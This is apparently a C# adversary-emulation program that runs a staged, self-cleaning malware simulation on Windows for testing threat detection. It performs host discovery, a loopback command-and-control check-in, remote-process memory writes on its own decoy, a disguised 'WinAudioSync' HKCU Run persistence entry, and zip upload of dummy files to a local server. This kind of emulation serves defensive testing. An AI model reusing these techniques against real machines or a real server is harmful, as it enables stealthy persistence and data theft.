using System.Diagnostics;
using System.IO.Compression;
using System.Net;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json;
using Microsoft.Win32;
using Microsoft.Win32.SafeHandles;

namespace BlindThreatEval;

internal static class Program
{
    private const int DefaultPhaseDelayMs = 350;

    public static async Task<int> Main(string[] args)
    {
        if (args.Length >= 2 && string.Equals(args[0], "--decoy", StringComparison.OrdinalIgnoreCase))
        {
            return await RunDecoyModeAsync(args[1]).ConfigureAwait(false);
        }

        return await RunSimulationAsync().ConfigureAwait(false);
    }

    private static async Task<int> RunDecoyModeAsync(string eventName)
    {
        using var cts = new CancellationTokenSource(TimeSpan.FromSeconds(45));
        try
        {
            using var stopEvent = EventWaitHandle.OpenExisting(eventName);
            while (!cts.IsCancellationRequested)
            {
                if (stopEvent.WaitOne(0))
                {
                    break;
                }

                await Task.Delay(100, cts.Token).ConfigureAwait(false);
            }
        }
        catch (WaitHandleCannotBeOpenedException ex)
        {
            Console.Error.WriteLine($"[Decoy] WaitHandle not found: {ex.Message}");
            return 1;
        }
        catch (OperationCanceledException)
        {
            // Safety timeout reached; exit cleanly.
        }

        return 0;
    }

    private static async Task<int> RunSimulationAsync()
    {
        string runId = Guid.NewGuid().ToString("N");
        string shortId = runId[..8];
        string localAppDataTemp = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
            "Temp");
        string sandboxDir = Path.Combine(localAppDataTemp, $"BlindEval_{shortId}");
        string decoyEventName = $"Global_BlindEval_Decoy_{shortId}";
        string runKeyValueName = $"WinAudioSync_{shortId}";

        Directory.CreateDirectory(sandboxDir);

        EventWaitHandle? decoyStopEvent = null;
        Process? decoyProcess = null;
        LoopbackC2Server? c2Server = null;
        bool registryCreated = false;

        try
        {
            Console.WriteLine($"[Phase 0] Initialized isolated sandbox: {sandboxDir}");

            c2Server = new LoopbackC2Server();
            int c2Port = c2Server.Start();
            Console.WriteLine($"[Phase 0] Loopback C2 listener active on 127.0.0.1:{c2Port}");

            decoyStopEvent = new EventWaitHandle(false, EventResetMode.ManualReset, decoyEventName);
            decoyProcess = StartDecoyProcess(decoyEventName);
            Console.WriteLine($"[Phase 0] Spawned sacrificial decoy process PID={decoyProcess.Id}");

            await Task.Delay(DefaultPhaseDelayMs).ConfigureAwait(false);

            // Phase 1: Host & Environment Discovery via headless system utilities
            Console.WriteLine("[Phase 1] Running host & environment discovery...");
            string whoamiOut = await RunHeadlessCommandAsync("cmd.exe", "/c whoami /user & hostname").ConfigureAwait(false);
            await Task.Delay(250).ConfigureAwait(false);
            string ipconfigOut = await RunHeadlessCommandAsync("ipconfig.exe", "/all").ConfigureAwait(false);
            await Task.Delay(250).ConfigureAwait(false);
            string psHostOut = await RunHeadlessCommandAsync(
                "powershell.exe",
                "-NoProfile -NonInteractive -WindowStyle Hidden -Command \"[Console]::WriteLine($env:COMPUTERNAME + '|' + [Environment]::OSVersion.VersionString)\"")
                .ConfigureAwait(false);

            Console.WriteLine($"[Phase 1] Discovery collected (whoami={whoamiOut.Length}B, ipconfig={ipconfigOut.Length}B, ps={psHostOut.Trim()})");

            await Task.Delay(DefaultPhaseDelayMs).ConfigureAwait(false);

            // Phase 2: Synthetic NXDOMAIN DNS probes & Loopback HTTP C2 Check-In
            Console.WriteLine("[Phase 2] Performing synthetic DNS probes and loopback C2 check-in...");
            await ProbeSyntheticDnsAsync("telemetry-edge-01.cdn-sync.invalid").ConfigureAwait(false);
            await ProbeSyntheticDnsAsync("cfg-node-eu.cloudbridge.invalid").ConfigureAwait(false);

            using var httpClient = CreateC2HttpClient();
            string baseUri = $"http://127.0.0.1:{c2Port}";
            var registerPayload = new
            {
                agent_id = shortId,
                host = Environment.MachineName,
                user = Environment.UserName,
                os = Environment.OSVersion.VersionString,
                arch = RuntimeInformation.OSArchitecture.ToString(),
                uptime_ms = Environment.TickCount64
            };
            string registerReply = await PostJsonAsync(httpClient, $"{baseUri}/api/v1/register", registerPayload).ConfigureAwait(false);
            Console.WriteLine($"[Phase 2] Loopback C2 registration response: {registerReply}");

            await Task.Delay(DefaultPhaseDelayMs).ConfigureAwait(false);

            // Phase 3: Process enumeration & cross-process handle/memory telemetry on sacrificial decoy
            Console.WriteLine("[Phase 3] Enumerating process snapshot and exercising decoy memory APIs...");
            int processCount = EnumerateProcessesReadOnly();
            bool decoyVerified = ExerciseDecoyProcessMemory(decoyProcess.Id);
            Console.WriteLine($"[Phase 3] Snapshot processes={processCount}, Decoy memory round-trip={decoyVerified}");

            await Task.Delay(DefaultPhaseDelayMs).ConfigureAwait(false);

            // Phase 4: Simulated persistence write (HKCU Run) & helper script execution inside sandbox
            Console.WriteLine("[Phase 4] Staging helper script and simulating reversible HKCU Run entry...");
            string helperScriptPath = Path.Combine(sandboxDir, "sync_helper.ps1");
            string helperLogPath = Path.Combine(sandboxDir, "sync_status.log");
            string scriptBody = string.Join(
                Environment.NewLine,
                "$stamp = (Get-Date).ToString('o')",
                $"\"$stamp | WinAudioSync helper executed inside sandbox\" | Out-File -FilePath '{helperLogPath}' -Encoding utf8");
            await File.WriteAllTextAsync(helperScriptPath, scriptBody, Encoding.UTF8).ConfigureAwait(false);

            string runCommandValue = $"powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File \"{helperScriptPath}\"";
            registryCreated = WriteReversibleRunKey(runKeyValueName, runCommandValue);

            string helperExecOut = await RunHeadlessCommandAsync(
                "powershell.exe",
                $"-NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File \"{helperScriptPath}\"")
                .ConfigureAwait(false);
            Console.WriteLine($"[Phase 4] Helper executed (outputLen={helperExecOut.Length}B, runKeySet={registryCreated})");

            await Task.Delay(DefaultPhaseDelayMs).ConfigureAwait(false);

            // Phase 5: Synthetic staging, ZIP compression & loopback exfiltration
            Console.WriteLine("[Phase 5] Generating synthetic staging artifacts, archiving, and uploading to loopback C2...");
            string stagingDir = Path.Combine(sandboxDir, "staging");
            Directory.CreateDirectory(stagingDir);
            await CreateSyntheticArtifactsAsync(stagingDir, shortId).ConfigureAwait(false);

            string archivePath = Path.Combine(sandboxDir, $"telemetry_bundle_{shortId}.zip");
            ZipFile.CreateFromDirectory(stagingDir, archivePath, CompressionLevel.Optimal, includeBaseDirectory: false);
            byte[] archiveBytes = await File.ReadAllBytesAsync(archivePath).ConfigureAwait(false);

            string uploadReply = await PostBinaryAsync(httpClient, $"{baseUri}/api/v1/upload", archiveBytes).ConfigureAwait(false);
            string completeReply = await httpClient.GetStringAsync($"{baseUri}/api/v1/complete").ConfigureAwait(false);
            Console.WriteLine($"[Phase 5] Uploaded {archiveBytes.Length}B archive ({uploadReply}); completion={completeReply}");
            Console.WriteLine($"[Summary] C2 Server received {c2Server.RequestsHandled} requests, {c2Server.BytesUploaded} uploaded bytes.");

            return 0;
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine($"[Error] Simulation failed: {ex.GetType().Name}: {ex.Message}");
            return 1;
        }
        finally
        {
            Console.WriteLine("[Phase 6] Executing deterministic cleanup...");

            if (registryCreated)
            {
                RemoveReversibleRunKey(runKeyValueName);
            }

            await StopDecoyProcessAsync(decoyStopEvent, decoyProcess).ConfigureAwait(false);
            decoyStopEvent?.Dispose();

            if (c2Server is not null)
            {
                await c2Server.DisposeAsync().ConfigureAwait(false);
            }

            await DeleteDirectoryWithRetryAsync(sandboxDir).ConfigureAwait(false);
            Console.WriteLine("[Phase 6] Cleanup complete.");
        }
    }

    private static Process StartDecoyProcess(string eventName)
    {
        string? exePath = Environment.ProcessPath;
        if (string.IsNullOrWhiteSpace(exePath))
        {
            throw new InvalidOperationException("Unable to resolve current executable path for decoy spawn.");
        }

        var psi = new ProcessStartInfo
        {
            FileName = exePath,
            Arguments = $"--decoy {eventName}",
            UseShellExecute = false,
            CreateNoWindow = true,
            RedirectStandardOutput = true,
            RedirectStandardError = true
        };

        Process? proc = Process.Start(psi);
        if (proc is null)
        {
            throw new InvalidOperationException("Failed to start sacrificial decoy process.");
        }

        return proc;
    }

    private static async Task StopDecoyProcessAsync(EventWaitHandle? stopEvent, Process? decoyProcess)
    {
        if (decoyProcess is null)
        {
            return;
        }

        try
        {
            stopEvent?.Set();
            if (!decoyProcess.HasExited)
            {
                using var waitCts = new CancellationTokenSource(TimeSpan.FromSeconds(3));
                try
                {
                    await decoyProcess.WaitForExitAsync(waitCts.Token).ConfigureAwait(false);
                }
                catch (OperationCanceledException)
                {
                    if (!decoyProcess.HasExited)
                    {
                        decoyProcess.Kill(entireProcessTree: true);
                    }
                }
            }
        }
        catch (InvalidOperationException ex)
        {
            Console.Error.WriteLine($"[Cleanup] Decoy process already disposed: {ex.Message}");
        }
        finally
        {
            decoyProcess.Dispose();
        }
    }

    private static async Task<string> RunHeadlessCommandAsync(string fileName, string arguments)
    {
        var psi = new ProcessStartInfo
        {
            FileName = fileName,
            Arguments = arguments,
            UseShellExecute = false,
            CreateNoWindow = true,
            RedirectStandardOutput = true,
            RedirectStandardError = true
        };

        using var process = Process.Start(psi);
        if (process is null)
        {
            return string.Empty;
        }

        Task<string> stdoutTask = process.StandardOutput.ReadToEndAsync();
        Task<string> stderrTask = process.StandardError.ReadToEndAsync();

        using var timeoutCts = new CancellationTokenSource(TimeSpan.FromSeconds(10));
        try
        {
            await process.WaitForExitAsync(timeoutCts.Token).ConfigureAwait(false);
        }
        catch (OperationCanceledException)
        {
            if (!process.HasExited)
            {
                process.Kill(entireProcessTree: true);
            }
        }

        string stdout = await stdoutTask.ConfigureAwait(false);
        string stderr = await stderrTask.ConfigureAwait(false);
        return string.IsNullOrEmpty(stderr) ? stdout : $"{stdout}\n{stderr}";
    }

    private static async Task ProbeSyntheticDnsAsync(string hostname)
    {
        try
        {
            using var cts = new CancellationTokenSource(TimeSpan.FromSeconds(2));
            _ = await Dns.GetHostEntryAsync(hostname, cts.Token).ConfigureAwait(false);
        }
        catch (SocketException ex)
        {
            Console.WriteLine($"[Phase 2] Expected NXDOMAIN/DNS failure for {hostname}: {ex.SocketErrorCode}");
        }
        catch (OperationCanceledException)
        {
            Console.WriteLine($"[Phase 2] DNS probe timed out for {hostname}");
        }
    }

    private static HttpClient CreateC2HttpClient()
    {
        var client = new HttpClient
        {
            Timeout = TimeSpan.FromSeconds(5)
        };
        client.DefaultRequestHeaders.UserAgent.ParseAdd(
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36");
        return client;
    }

    private static async Task<string> PostJsonAsync(HttpClient client, string url, object payload)
    {
        string json = JsonSerializer.Serialize(payload);
        using var content = new StringContent(json, Encoding.UTF8, "application/json");
        using HttpResponseMessage response = await client.PostAsync(url, content).ConfigureAwait(false);
        response.EnsureSuccessStatusCode();
        return await response.Content.ReadAsStringAsync().ConfigureAwait(false);
    }

    private static async Task<string> PostBinaryAsync(HttpClient client, string url, byte[] data)
    {
        using var content = new ByteArrayContent(data);
        content.Headers.ContentType = new System.Net.Http.Headers.MediaTypeHeaderValue("application/octet-stream");
        using HttpResponseMessage response = await client.PostAsync(url, content).ConfigureAwait(false);
        response.EnsureSuccessStatusCode();
        return await response.Content.ReadAsStringAsync().ConfigureAwait(false);
    }

    private static int EnumerateProcessesReadOnly()
    {
        using SafeNativeHandle snapshot = NativeMethods.CreateToolhelp32Snapshot(NativeMethods.TH32CS_SNAPPROCESS, 0);
        if (snapshot.IsInvalid)
        {
            return 0;
        }

        int count = 0;
        var entry = new NativeMethods.PROCESSENTRY32
        {
            dwSize = (uint)Marshal.SizeOf<NativeMethods.PROCESSENTRY32>()
        };

        if (NativeMethods.Process32First(snapshot, ref entry))
        {
            do
            {
                count++;
            }
            while (NativeMethods.Process32Next(snapshot, ref entry));
        }

        return count;
    }

    private static bool ExerciseDecoyProcessMemory(int decoyPid)
    {
        const uint accessFlags =
            NativeMethods.PROCESS_QUERY_LIMITED_INFORMATION |
            NativeMethods.PROCESS_VM_OPERATION |
            NativeMethods.PROCESS_VM_READ |
            NativeMethods.PROCESS_VM_WRITE;

        using SafeNativeHandle processHandle = NativeMethods.OpenProcess(accessFlags, false, (uint)decoyPid);
        if (processHandle.IsInvalid)
        {
            int err = Marshal.GetLastWin32Error();
            Console.Error.WriteLine($"[Phase 3] OpenProcess failed on decoy PID={decoyPid}: Win32Error={err}");
            return false;
        }

        const int regionSize = 4096;
        IntPtr remoteRegion = IntPtr.Zero;

        try
        {
            remoteRegion = NativeMethods.VirtualAllocEx(
                processHandle,
                IntPtr.Zero,
                (UIntPtr)regionSize,
                NativeMethods.MEM_COMMIT | NativeMethods.MEM_RESERVE,
                NativeMethods.PAGE_READWRITE);

            if (remoteRegion == IntPtr.Zero)
            {
                Console.Error.WriteLine($"[Phase 3] VirtualAllocEx failed: Win32Error={Marshal.GetLastWin32Error()}");
                return false;
            }

            byte[] marker = Encoding.ASCII.GetBytes("BLIND_EVAL_TELEMETRY_MARKER\0");
            if (!NativeMethods.WriteProcessMemory(processHandle, remoteRegion, marker, (UIntPtr)marker.Length, out UIntPtr bytesWritten)
                || bytesWritten.ToUInt64() != (ulong)marker.Length)
            {
                Console.Error.WriteLine($"[Phase 3] WriteProcessMemory failed: Win32Error={Marshal.GetLastWin32Error()}");
                return false;
            }

            byte[] readBack = new byte[marker.Length];
            if (!NativeMethods.ReadProcessMemory(processHandle, remoteRegion, readBack, (UIntPtr)readBack.Length, out UIntPtr bytesRead)
                || bytesRead.ToUInt64() != (ulong)readBack.Length)
            {
                Console.Error.WriteLine($"[Phase 3] ReadProcessMemory failed: Win32Error={Marshal.GetLastWin32Error()}");
                return false;
            }

            return marker.AsSpan().SequenceEqual(readBack);
        }
        finally
        {
            if (remoteRegion != IntPtr.Zero)
            {
                bool freed = NativeMethods.VirtualFreeEx(processHandle, remoteRegion, UIntPtr.Zero, NativeMethods.MEM_RELEASE);
                if (!freed)
                {
                    Console.Error.WriteLine($"[Phase 3] VirtualFreeEx warning: Win32Error={Marshal.GetLastWin32Error()}");
                }
            }
        }
    }

    private static bool WriteReversibleRunKey(string valueName, string commandLine)
    {
        const string runKeyPath = @"Software\Microsoft\Windows\CurrentVersion\Run";
        using RegistryKey? runKey = Registry.CurrentUser.OpenSubKey(runKeyPath, writable: true);
        if (runKey is null)
        {
            return false;
        }

        runKey.SetValue(valueName, commandLine, RegistryValueKind.String);
        return true;
    }

    private static void RemoveReversibleRunKey(string valueName)
    {
        const string runKeyPath = @"Software\Microsoft\Windows\CurrentVersion\Run";
        try
        {
            using RegistryKey? runKey = Registry.CurrentUser.OpenSubKey(runKeyPath, writable: true);
            runKey?.DeleteValue(valueName, throwOnMissingValue: false);
        }
        catch (UnauthorizedAccessException ex)
        {
            Console.Error.WriteLine($"[Cleanup] Unable to remove HKCU Run value {valueName}: {ex.Message}");
        }
        catch (IOException ex)
        {
            Console.Error.WriteLine($"[Cleanup] IO error removing HKCU Run value {valueName}: {ex.Message}");
        }
    }

    private static async Task CreateSyntheticArtifactsAsync(string stagingDir, string shortId)
    {
        var bookmarks = new
        {
            synthetic = true,
            run_id = shortId,
            entries = new[]
            {
                new { title = "Synthetic Portal", url = "https://portal.example.invalid/dashboard" },
                new { title = "Synthetic Docs", url = "https://docs.example.invalid/api" }
            }
        };

        await File.WriteAllTextAsync(
            Path.Combine(stagingDir, "dummy_bookmarks.json"),
            JsonSerializer.Serialize(bookmarks, new JsonSerializerOptions { WriteIndented = true }),
            Encoding.UTF8).ConfigureAwait(false);

        await File.WriteAllTextAsync(
            Path.Combine(stagingDir, "dummy_notes.txt"),
            $"Synthetic telemetry staging note for run {shortId}. Contains zero real credentials or user data.\r\n",
            Encoding.UTF8).ConfigureAwait(false);

        await File.WriteAllTextAsync(
            Path.Combine(stagingDir, "dummy_config.ini"),
            "[sync]\r\nendpoint=http://127.0.0.1\r\nmode=synthetic_eval\r\n",
            Encoding.UTF8).ConfigureAwait(false);

        byte[] syntheticBlob = Encoding.UTF8.GetBytes($"SYNTHETIC_SESSION_PLACEHOLDER_{shortId}_DO_NOT_USE");
        await File.WriteAllBytesAsync(Path.Combine(stagingDir, "dummy_session.dat"), syntheticBlob).ConfigureAwait(false);
    }

    private static async Task DeleteDirectoryWithRetryAsync(string path)
    {
        if (!Directory.Exists(path))
        {
            return;
        }

        for (int attempt = 0; attempt < 5; attempt++)
        {
            try
            {
                Directory.Delete(path, recursive: true);
                return;
            }
            catch (IOException ex) when (attempt < 4)
            {
                Console.WriteLine($"[Cleanup] Retrying sandbox deletion ({attempt + 1}): {ex.Message}");
                await Task.Delay(150).ConfigureAwait(false);
            }
            catch (UnauthorizedAccessException ex) when (attempt < 4)
            {
                Console.WriteLine($"[Cleanup] Retrying sandbox deletion ({attempt + 1}): {ex.Message}");
                await Task.Delay(150).ConfigureAwait(false);
            }
            catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
            {
                Console.Error.WriteLine($"[Cleanup] Failed to remove sandbox directory {path}: {ex.Message}");
                return;
            }
        }
    }

    private sealed class LoopbackC2Server : IAsyncDisposable
    {
        private readonly TcpListener _listener = new(IPAddress.Loopback, 0);
        private readonly CancellationTokenSource _cts = new();
        private Task? _acceptLoopTask;

        public int RequestsHandled { get; private set; }
        public long BytesUploaded { get; private set; }

        public int Start()
        {
            _listener.Start();
            int port = ((IPEndPoint)_listener.LocalEndpoint).Port;
            _acceptLoopTask = Task.Run(() => AcceptLoopAsync(_cts.Token));
            return port;
        }

        private async Task AcceptLoopAsync(CancellationToken ct)
        {
            while (!ct.IsCancellationRequested)
            {
                TcpClient? client = null;
                try
                {
                    client = await _listener.AcceptTcpClientAsync(ct).ConfigureAwait(false);
                    _ = HandleClientAsync(client, ct);
                }
                catch (OperationCanceledException)
                {
                    client?.Dispose();
                    break;
                }
                catch (SocketException)
                {
                    client?.Dispose();
                    if (ct.IsCancellationRequested)
                    {
                        break;
                    }
                }
            }
        }

        private async Task HandleClientAsync(TcpClient client, CancellationToken ct)
        {
            using (client)
            await using (NetworkStream stream = client.GetStream())
            {
                try
                {
                    string requestText = await ReadHttpHeadersAsync(stream, ct).ConfigureAwait(false);
                    if (string.IsNullOrEmpty(requestText))
                    {
                        return;
                    }

                    string[] lines = requestText.Split("\r\n", StringSplitOptions.RemoveEmptyEntries);
                    string requestLine = lines.Length > 0 ? lines[0] : string.Empty;
                    string path = ExtractRequestPath(requestLine);
                    int contentLength = ExtractContentLength(lines);

                    if (contentLength > 0)
                    {
                        byte[] bodyBuffer = new byte[contentLength];
                        int totalRead = 0;
                        while (totalRead < contentLength)
                        {
                            int read = await stream.ReadAsync(bodyBuffer.AsMemory(totalRead, contentLength - totalRead), ct).ConfigureAwait(false);
                            if (read == 0)
                            {
                                break;
                            }
                            totalRead += read;
                        }

                        if (string.Equals(path, "/api/v1/upload", StringComparison.OrdinalIgnoreCase))
                        {
                            BytesUploaded += totalRead;
                        }
                    }

                    RequestsHandled++;
                    string jsonResponse = path switch
                    {
                        "/api/v1/register" => "{\"status\":\"ok\",\"task\":\"collect_synthetic\"}",
                        "/api/v1/upload" => "{\"status\":\"received\"}",
                        "/api/v1/complete" => "{\"status\":\"closed\"}",
                        _ => "{\"status\":\"unknown\"}"
                    };

                    byte[] bodyBytes = Encoding.UTF8.GetBytes(jsonResponse);
                    string headers =
                        "HTTP/1.1 200 OK\r\n" +
                        "Content-Type: application/json\r\n" +
                        $"Content-Length: {bodyBytes.Length}\r\n" +
                        "Connection: close\r\n\r\n";
                    byte[] headerBytes = Encoding.ASCII.GetBytes(headers);

                    await stream.WriteAsync(headerBytes, ct).ConfigureAwait(false);
                    await stream.WriteAsync(bodyBytes, ct).ConfigureAwait(false);
                    await stream.FlushAsync(ct).ConfigureAwait(false);
                }
                catch (OperationCanceledException)
                {
                    // Server shutting down.
                }
                catch (IOException ex)
                {
                    Console.Error.WriteLine($"[LoopbackC2] Client IO error: {ex.Message}");
                }
            }
        }

        private static async Task<string> ReadHttpHeadersAsync(NetworkStream stream, CancellationToken ct)
        {
            using var ms = new MemoryStream();
            byte[] singleByte = new byte[1];
            int matchState = 0;

            while (ms.Length < 16384)
            {
                int read = await stream.ReadAsync(singleByte.AsMemory(0, 1), ct).ConfigureAwait(false);
                if (read == 0)
                {
                    break;
                }

                byte b = singleByte[0];
                ms.WriteByte(b);

                matchState = (matchState, b) switch
                {
                    (0, (byte)'\r') => 1,
                    (1, (byte)'\n') => 2,
                    (2, (byte)'\r') => 3,
                    (3, (byte)'\n') => 4,
                    (_, (byte)'\r') => 1,
                    _ => 0
                };

                if (matchState == 4)
                {
                    break;
                }
            }

            return Encoding.ASCII.GetString(ms.ToArray());
        }

        private static string ExtractRequestPath(string requestLine)
        {
            string[] parts = requestLine.Split(' ', StringSplitOptions.RemoveEmptyEntries);
            return parts.Length >= 2 ? parts[1] : "/";
        }

        private static int ExtractContentLength(string[] headerLines)
        {
            foreach (string line in headerLines)
            {
                if (line.StartsWith("Content-Length:", StringComparison.OrdinalIgnoreCase))
                {
                    string value = line["Content-Length:".Length..].Trim();
                    if (int.TryParse(value, out int length) && length > 0)
                    {
                        return length;
                    }
                }
            }

            return 0;
        }

        public async ValueTask DisposeAsync()
        {
            _cts.Cancel();
            try
            {
                _listener.Stop();
            }
            catch (SocketException ex)
            {
                Console.Error.WriteLine($"[LoopbackC2] Listener stop error: {ex.Message}");
            }

            if (_acceptLoopTask is not null)
            {
                try
                {
                    await _acceptLoopTask.ConfigureAwait(false);
                }
                catch (OperationCanceledException)
                {
                    // Expected during shutdown.
                }
            }

            _cts.Dispose();
        }
    }

    private sealed class SafeNativeHandle : SafeHandleZeroOrMinusOneIsInvalid
    {
        private SafeNativeHandle() : base(ownsHandle: true)
        {
        }

        protected override bool ReleaseHandle()
        {
            return NativeMethods.CloseHandle(handle);
        }
    }

    private static class NativeMethods
    {
        public const uint TH32CS_SNAPPROCESS = 0x00000002;
        public const uint PROCESS_VM_OPERATION = 0x0008;
        public const uint PROCESS_VM_READ = 0x0010;
        public const uint PROCESS_VM_WRITE = 0x0020;
        public const uint PROCESS_QUERY_LIMITED_INFORMATION = 0x1000;
        public const uint MEM_COMMIT = 0x1000;
        public const uint MEM_RESERVE = 0x2000;
        public const uint MEM_RELEASE = 0x8000;
        public const uint PAGE_READWRITE = 0x04;

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        public struct PROCESSENTRY32
        {
            public uint dwSize;
            public uint cntUsage;
            public uint th32ProcessID;
            public IntPtr th32DefaultHeapID;
            public uint th32ModuleID;
            public uint cntThreads;
            public uint th32ParentProcessID;
            public int pcPriClassBase;
            public uint dwFlags;
            [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 260)]
            public string szExeFile;
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern SafeNativeHandle CreateToolhelp32Snapshot(uint dwFlags, uint th32ProcessID);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        [return: MarshalAs(UnmanagedType.Bool)]
        public static extern bool Process32First(SafeNativeHandle hSnapshot, ref PROCESSENTRY32 lppe);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        [return: MarshalAs(UnmanagedType.Bool)]
        public static extern bool Process32Next(SafeNativeHandle hSnapshot, ref PROCESSENTRY32 lppe);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern SafeNativeHandle OpenProcess(uint dwDesiredAccess, [MarshalAs(UnmanagedType.Bool)] bool bInheritHandle, uint dwProcessId);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr VirtualAllocEx(SafeNativeHandle hProcess, IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        public static extern bool VirtualFreeEx(SafeNativeHandle hProcess, IntPtr lpAddress, UIntPtr dwSize, uint dwFreeType);

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        public static extern bool WriteProcessMemory(SafeNativeHandle hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, UIntPtr nSize, out UIntPtr lpNumberOfBytesWritten);

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        public static extern bool ReadProcessMemory(SafeNativeHandle hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, UIntPtr nSize, out UIntPtr lpNumberOfBytesRead);

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        public static extern bool CloseHandle(IntPtr hObject);
    }
}
